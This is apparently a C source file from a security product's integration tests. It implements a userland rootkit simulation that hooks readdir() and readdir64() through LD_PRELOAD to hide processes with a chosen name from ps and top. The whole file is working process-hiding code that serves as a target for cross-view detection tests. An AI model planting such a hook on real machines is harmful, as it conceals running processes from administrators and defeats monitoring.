// SPDX-License-Identifier: MIT
// Copyright (c) GrabDEV.NET
//
// Minimal userland rootkit simulation for GrabSEC's integration tests.
// Same technique as libprocesshider: when preloaded (LD_PRELOAD or
// /etc/ld.so.preload) it hooks readdir()/readdir64() and drops every
// /proc/<pid> entry whose command name equals HIDDEN_NAME, so `ps` and
// `top` no longer list the process. It hides nothing from statically
// linked programs, which is exactly what GrabSEC's cross-view relies on.
//
// Build: cc -shared -fPIC -O2 -DHIDDEN_NAME='"sim_hidden"' -o libsimhide.so processhider.c -ldl
// Only ever load it inside a disposable container or VM.

#define _GNU_SOURCE
#include <dirent.h>
#include <dlfcn.h>
#include <stdio.h>
#include <string.h>
#include <unistd.h>

#ifndef HIDDEN_NAME
#define HIDDEN_NAME "sim_hidden"
#endif

static int dir_is_proc(DIR *dirp) {
    char link[64], path[256];
    snprintf(link, sizeof link, "/proc/self/fd/%d", dirfd(dirp));
    ssize_t n = readlink(link, path, sizeof path - 1);
    if (n < 0) return 0;
    path[n] = '\0';
    return strcmp(path, "/proc") == 0;
}

static int is_hidden(const char *name) {
    for (const char *c = name; *c; c++)
        if (*c < '0' || *c > '9') return 0;
    char path[64], comm[64] = {0};
    snprintf(path, sizeof path, "/proc/%s/comm", name);
    FILE *f = fopen(path, "r");
    if (!f) return 0;
    if (!fgets(comm, sizeof comm, f)) comm[0] = '\0';
    fclose(f);
    comm[strcspn(comm, "\n")] = '\0';
    return strcmp(comm, HIDDEN_NAME) == 0;
}

#define HOOK(fn, ent)                                                          \
    struct ent *fn(DIR *dirp) {                                                \
        static struct ent *(*orig)(DIR *) = NULL;                              \
        if (!orig) orig = (struct ent * (*)(DIR *)) dlsym(RTLD_NEXT, #fn);     \
        struct ent *e;                                                         \
        while ((e = orig(dirp)) != NULL) {                                     \
            if (!(dir_is_proc(dirp) && is_hidden(e->d_name))) break;           \
        }                                                                      \
        return e;                                                              \
    }

HOOK(readdir, dirent)
HOOK(readdir64, dirent64)
